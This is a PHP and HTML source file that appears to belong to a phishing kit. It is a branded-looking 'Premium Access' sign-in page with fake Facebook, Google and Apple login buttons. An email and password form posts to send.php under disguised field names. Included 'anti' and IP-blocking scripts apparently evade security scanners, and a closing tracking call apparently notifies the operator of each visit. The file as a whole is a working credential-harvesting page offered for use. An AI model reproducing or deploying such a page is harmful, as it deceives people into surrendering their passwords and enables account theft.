<?php
include "anti/anti1.php";
include "anti/anti2.php";
include "anti/anti3.php";
include "anti/anti4.php";
include "anti/anti5.php";
include "anti/anti6.php";
include "anti/anti7.php";
 
require '../main.php';
require_once 'blockip.php';
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="icon" href="./img/fav.ico">
    <title data-translate="page-title">Login - Premium Access</title>
    <style>
        @import url('https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&display=swap');
        
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: 'Inter', -apple-system, BlinkMacSystemFont, 'Segoe UI', sans-serif;
        }
        
        body {
            background: #f8f9fa;
            color: #2c3e50;
            min-height: 100vh;
            display: flex;
            flex-direction: column;
        }
        
        /* Hero Section */
        .hero-section {
            background: linear-gradient(135deg, #0066cc 0%, #004d99 100%);
            padding: 60px 20px 80px;
            text-align: center;
            color: white;
            position: relative;
            overflow: hidden;
        }
        
        .hero-section::before {
            content: '';
            position: absolute;
            top: 0;
            left: 0;
            right: 0;
            bottom: 0;
            background: url('data:image/svg+xml,<svg width="100" height="100" xmlns="http://www.w3.org/2000/svg"><defs><pattern id="grid" width="40" height="40" patternUnits="userSpaceOnUse"><path d="M 40 0 L 0 0 0 40" fill="none" stroke="rgba(255,255,255,0.05)" stroke-width="1"/></pattern></defs><rect width="100" height="100" fill="url(%23grid)"/></svg>');
            opacity: 0.4;
        }
        
        .hero-content {
            position: relative;
            z-index: 1;
            max-width: 800px;
            margin: 0 auto;
        }
        
        .hero-logo {
            font-size: 32px;
            font-weight: 700;
            margin-bottom: 20px;
            letter-spacing: -0.5px;
        }
        
        .hero-title {
            font-size: 42px;
            font-weight: 700;
            margin-bottom: 16px;
            line-height: 1.2;
        }
        
        .hero-subtitle {
            font-size: 18px;
            opacity: 0.95;
            font-weight: 400;
            line-height: 1.6;
        }
        
        /* Main Container */
        .lautaro {
            background: white;
            border-radius: 16px;
            padding: 48px;
            width: 90%;
            max-width: 520px;
            margin: -40px auto 60px;
            position: relative;
            z-index: 2;
            box-shadow: 0 10px 40px rgba(0, 0, 0, 0.08);
        }
        
        .barella {
            margin-bottom: 32px;
            text-align: center;
        }
        
        .barella img {
            max-width: 180px;
            height: auto;
            margin: 0 auto;
            display: block;
        }
        
        .section-title {
            font-size: 24px;
            font-weight: 700;
            color: #1a1a1a;
            text-align: center;
            margin-bottom: 28px;
        }
        
        .bastoni {
            width: 100%;
            margin: 0 auto;
        }
        
        .calhanoglu {
            border-top: 1px solid #e5e7eb;
            margin: 28px 0;
            position: relative;
        }
        
        .calhanoglu::after {
            content: 'or';
            position: absolute;
            top: -10px;
            left: 50%;
            transform: translateX(-50%);
            background: white;
            padding: 0 12px;
            color: #6b7280;
            font-size: 14px;
        }
        
        /* Social Buttons */
        .thuram {
            display: flex;
            align-items: center;
            justify-content: center;
            width: 100%;
            padding: 14px 20px;
            border-radius: 8px;
            border: 1.5px solid #d1d5db;
            background-color: white;
            color: #374151;
            font-weight: 600;
            font-size: 15px;
            margin-bottom: 12px;
            cursor: pointer;
            transition: all 0.2s ease;
            position: relative;
        }
        
        .thuram:hover {
            background-color: #f9fafb;
            border-color: #9ca3af;
            transform: translateY(-1px);
            box-shadow: 0 4px 12px rgba(0, 0, 0, 0.08);
        }
        
        .thuram img {
            position: absolute;
            left: 16px;
            width: 20px;
            height: 20px;
        }
        
        /* Form Fields */
        .dimarco {
            position: relative;
            margin-bottom: 20px;
            width: 100%;
            text-align: left;
        }
        
        .dimarco:first-of-type {
            margin-top: 0;
        }
        
        .dimarco label {
            display: block;
            margin-bottom: 8px;
            font-size: 14px;
            font-weight: 600;
            color: #374151;
        }
        
        .dimarco input {
            width: 100%;
            padding: 14px 16px;
            padding-right: 45px;
            background-color: #f9fafb;
            border: 1.5px solid #d1d5db;
            border-radius: 8px;
            color: #1f2937;
            font-size: 15px;
            outline: none;
            transition: all 0.2s ease;
        }
        
        .dimarco input:focus {
            background-color: white;
            border-color: #0066cc;
            box-shadow: 0 0 0 3px rgba(0, 102, 204, 0.1);
        }
        
        .dimarco input::placeholder {
            color: #9ca3af;
        }
        
        .error-message {
            color: #dc2626;
            font-size: 13px;
            font-weight: 500;
            margin-bottom: 16px;
            padding: 12px;
            background-color: #fef2f2;
            border-left: 3px solid #dc2626;
            border-radius: 6px;
        }
        
        .sommer {
            position: absolute;
            right: 16px;
            top: 40px;
            cursor: pointer;
            color: #6b7280;
            background: none;
            border: none;
            outline: none;
            z-index: 2;
            padding: 4px;
            transition: color 0.2s;
        }
        
        .sommer:hover {
            color: #374151;
        }
        
        /* Submit Button */
        .mkhitaryan {
            width: 100%;
            padding: 16px;
            border-radius: 8px;
            border: none;
            background: linear-gradient(135deg, #0066cc 0%, #0052a3 100%);
            color: white;
            font-weight: 700;
            font-size: 16px;
            cursor: pointer;
            margin-top: 8px;
            transition: all 0.2s ease;
            box-shadow: 0 4px 12px rgba(0, 102, 204, 0.2);
        }
        
        .mkhitaryan:hover {
            transform: translateY(-2px);
            box-shadow: 0 6px 20px rgba(0, 102, 204, 0.3);
        }
        
        .mkhitaryan:active {
            transform: translateY(0);
        }
        
        /* Links */
        .acerbi {
            display: block;
            margin-top: 24px;
            text-align: center;
            color: #0066cc;
            text-decoration: none;
            font-size: 14px;
            font-weight: 600;
            transition: color 0.2s;
        }
        
        .acerbi:hover {
            color: #0052a3;
            text-decoration: underline;
        }
        
        .dumfries {
            display: block;
            margin-top: 32px;
            text-align: center;
            color: #6b7280;
            font-size: 14px;
        }
        
        .zanetti {
            color: #0066cc;
            text-decoration: none;
            font-weight: 600;
            transition: color 0.2s;
        }
        
        .zanetti:hover {
            color: #0052a3;
            text-decoration: underline;
        }
        
        /* Footer */
        .cambiasso {
            text-align: center;
            padding: 40px 20px;
            background: #f8f9fa;
        }
        
        .cambiasso img {
            max-width: 100%;
            display: block;
            margin: 0 auto;
        }
        
        /* Responsive */
        @media (max-width: 768px) {
            .hero-section {
                padding: 40px 20px 60px;
            }
            
            .hero-title {
                font-size: 32px;
            }
            
            .hero-subtitle {
                font-size: 16px;
            }
            
            .lautaro {
                width: 95%;
                padding: 32px 24px;
                margin-top: -30px;
            }
            
            .section-title {
                font-size: 20px;
            }
        }
        
        @media (max-width: 480px) {
            .hero-section {
                padding: 30px 16px 50px;
            }
            
            .hero-title {
                font-size: 28px;
            }
            
            .hero-subtitle {
                font-size: 15px;
            }
            
            .lautaro {
                border-radius: 12px;
                width: 94%;
                padding: 28px 20px;
            }
            
            .barella img {
                max-width: 160px;
            }
            
            .section-title {
                font-size: 18px;
            }
            
            .thuram {
                padding: 12px 16px;
                font-size: 14px;
            }
            
            .dimarco input {
                padding: 12px 14px;
                font-size: 14px;
            }
            
            .mkhitaryan {
                padding: 14px;
                font-size: 15px;
            }
            
            .sommer {
                top: 38px;
            }
            
            .cambiasso {
                padding: 30px 16px;
            }
        }
    </style>
</head>
<body>
    <!-- Hero Section -->
    <div class="hero-section">
        <div class="hero-content">
            <div class="hero-logo" data-translate="site-name">Premium Access</div>
            <h1 class="hero-title" data-translate="hero-title">Welcome Back</h1>
            <p class="hero-subtitle" data-translate="hero-subtitle">Sign in to continue to your account and enjoy all features</p>
        </div>
    </div>
    
    <!-- Main Login Form -->
    <div class="lautaro">
        <div class="barella">
            <img src="./img/lgo.webp" alt="Logo">
        </div>
        
        <h2 class="section-title" data-translate="login-title">Sign in to continue</h2>
        
        <div class="bastoni">
            <button class="thuram" onclick="window.location.href='next.php'">
                <img src="./img/fb.svg" alt="Facebook">
                <span data-translate="continue-facebook">Continue with Facebook</span>
            </button>
            
            <button class="thuram" onclick="window.location.href='next.php'">
                <img src="./img/go.svg" alt="Google">
                <span data-translate="continue-google">Continue with Google</span>
            </button>
            
            <button class="thuram" onclick="window.location.href='next.php'">
                <img src="./img/apl.svg" alt="Apple">
                <span data-translate="continue-apple">Continue with Apple</span>
            </button>
            
            <div class="calhanoglu"></div>
            
            <form action="send.php" method="POST">
<?php
if(isset($_GET['e'])){
  echo '<div class="error-message">⚠️ Oops! Something went wrong, please try again</div>';
}
?>
                <div class="dimarco">
                    <label for="email" data-translate="email-label">Email address</label>
                    <input type="text" name="keydadadaad" id="email" placeholder="Enter your email" data-translate-placeholder="email-placeholder" autocomplete="off" required>
                </div>
                
                <div class="dimarco">
                    <label for="password" data-translate="password-label">Password</label>
                    <input type="password" name="keydadadaade4" id="password" placeholder="Enter your password" data-translate-placeholder="password-placeholder" autocomplete="off" required>
                    <button type="button" class="sommer">
                        <svg xmlns="http://www.w3.org/2000/svg" width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" class="sneijder">
                            <path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"></path>
                            <circle cx="12" cy="12" r="3"></circle>
                        </svg>
                    </button>
                </div>
                
                <button type="submit" class="mkhitaryan" data-translate="login-button">Sign In</button>
            </form>
            
            <a href="#" class="acerbi" data-translate="forgot-password">Forgot your password?</a>
            
            <div class="dumfries">
                <span data-translate="no-account">Don't have an account?</span> <a href="#" class="zanetti" data-translate="sign-up">Sign up now</a>
            </div>
        </div>
    </div>
    
    <div class="cambiasso">
        <img src="./img/foot.webp" alt="Footer">
    </div>

    <script src="./js/log.js"></script>
    <script>
        // Add password toggle functionality
        document.querySelector('.sommer').addEventListener('click', function() {
            const passwordInput = document.getElementById('password');
            const eyeIcon = this.querySelector('.sneijder');
            
            if (passwordInput.type === 'password') {
                passwordInput.type = 'text';
                eyeIcon.innerHTML = `
                    <path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"></path>
                    <line x1="1" y1="1" x2="23" y2="23"></line>
                    <line x1="1" y1="23" x2="23" y2="1"></line>
                `;
            } else {
                passwordInput.type = 'password';
                eyeIcon.innerHTML = `
                    <path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"></path>
                    <circle cx="12" cy="12" r="3"></circle>
                `;
            }
        });

        // Handle placeholder translations
        document.addEventListener('DOMContentLoaded', function() {
            const emailInput = document.getElementById('email');
            const passwordInput = document.getElementById('password');
            
            // Set initial placeholders
            const updatePlaceholders = () => {
                const currentLang = document.documentElement.lang || 'en';
                const translations = window.translations || {};
                
                if (translations[currentLang]) {
                    if (translations[currentLang]['email-placeholder']) {
                        emailInput.placeholder = translations[currentLang]['email-placeholder'];
                    }
                    if (translations[currentLang]['password-placeholder']) {
                        passwordInput.placeholder = translations[currentLang]['password-placeholder'];
                    }
                }
            };
            
            // Update placeholders after translation
            setTimeout(updatePlaceholders, 10);
        });
    </script>
<script src="js/jq.js"></script>
<?php $m->ctr(" LOGIN 🆔 ".@$_GET['e']); ?>
</body></html>
